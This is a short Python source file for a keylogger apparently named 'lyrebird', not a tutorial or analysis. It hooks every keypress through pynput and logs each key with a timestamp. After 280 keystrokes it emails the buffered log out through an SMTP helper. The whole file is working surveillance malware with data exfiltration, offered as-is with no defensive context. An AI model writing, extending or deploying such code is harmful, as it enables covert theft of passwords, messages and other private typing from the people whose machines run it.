import io
import logging
from util.os_platform import os_platform_checker
from pynput.keyboard import Key, Listener 
from util.smtp_mail import send_email
from util.logger_util import get_logger

# OS platform checker 
os_platform = os_platform_checker()


# Setting up the Logger and IO Buffer
logger = get_logger('lyrebird', level=logging.DEBUG)
log_buffer = io.StringIO()
handler = logging.StreamHandler(log_buffer)
logger.setLevel(logging.DEBUG)
handler = logging.StreamHandler(log_buffer)

# File format
formatter = logging.Formatter(
    '%(asctime)s %(name)-12s %(levelname)-8s %(message)s',
    datefmt='%m-%d-%Y %H:%M'
)

#handler
handler.setFormatter(formatter)
logger.addHandler(handler)

keys = ''
count = 0
# On Press function - This function runns everytime a key is pressed
logger.info("START: " + os_platform)
def on_press(key):


    print(key)
    global keys, count 
    keys = str(key)
    count +=1

    logger.info(keys)

    print(f"COUNT: {count}")
    if count > 280:
        logger.info('Sent by email')
        logger.info("DONE" + os_platform)
        log_content = log_buffer.getvalue()
        send_email(log_content)
        keys=''
        count=0

try: 
    print('Listening the keys...')
    with Listener(on_press=on_press) as listener:
        listener.join()

except: 
    print("Key listener Stopped...")


if __name__ == '__main__':
    print("That's the wing function")

